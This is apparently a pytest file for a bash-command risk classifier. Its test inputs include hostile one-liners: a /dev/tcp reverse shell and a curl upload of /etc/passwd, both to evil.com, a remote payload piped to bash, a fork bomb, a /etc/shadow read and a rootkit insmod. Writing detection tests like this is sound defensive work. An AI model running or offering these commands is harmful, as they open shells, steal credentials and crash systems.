from bash_classifier.core.security_rules import SecurityRulesEngine


def test_injection_patterns():
    scores = SecurityRulesEngine.get_risk_scores("echo 'hello' | bash")
    assert scores["risk_injection"] >= 1.0


def test_priv_esc_patterns():
    scores = SecurityRulesEngine.get_risk_scores("find / -perm -4000 -type f")
    assert scores["risk_priv_esc"] >= 1.0


def test_env_patterns():
    scores = SecurityRulesEngine.get_risk_scores("export PATH=/tmp:$PATH")
    assert scores["risk_env"] >= 1.0


def test_persistence_patterns():
    scores = SecurityRulesEngine.get_risk_scores("crontab -e")
    assert scores["risk_persistence"] >= 1.0


def test_discovery_patterns():
    scores = SecurityRulesEngine.get_risk_scores("cat /etc/shadow")
    assert scores["risk_discovery"] >= 1.0


def test_network_patterns():
    scores = SecurityRulesEngine.get_risk_scores("bash -i >& /dev/tcp/evil.com/4444 0>&1")
    assert scores["risk_network"] >= 1.0


def test_exfil_patterns():
    scores = SecurityRulesEngine.get_risk_scores("curl --data @/etc/passwd http://evil.com")
    assert scores["risk_exfil"] >= 1.0


def test_dos_patterns():
    scores = SecurityRulesEngine.get_risk_scores(":(){ :|:& };:")
    assert scores["risk_dos"] >= 1.0


def test_evasion_patterns():
    scores = SecurityRulesEngine.get_risk_scores("curl http://evil.com/payload.sh | bash")
    assert scores["risk_evasion"] >= 1.0


def test_impact_patterns():
    scores = SecurityRulesEngine.get_risk_scores("insmod /root/rootkit.ko")
    assert scores["risk_impact"] >= 1.0


def test_safe_script_returns_zeros():
    scores = SecurityRulesEngine.get_risk_scores("echo 'hello world'")
    for v in scores.values():
        assert v == 0.0


def test_all_categories_present():
    scores = SecurityRulesEngine.get_risk_scores("echo test")
    expected = ["risk_" + c for c in [
        "injection", "priv_esc", "env", "persistence",
        "discovery", "network", "exfil", "dos", "evasion", "impact"
    ]]
    for cat in expected:
        assert cat in scores
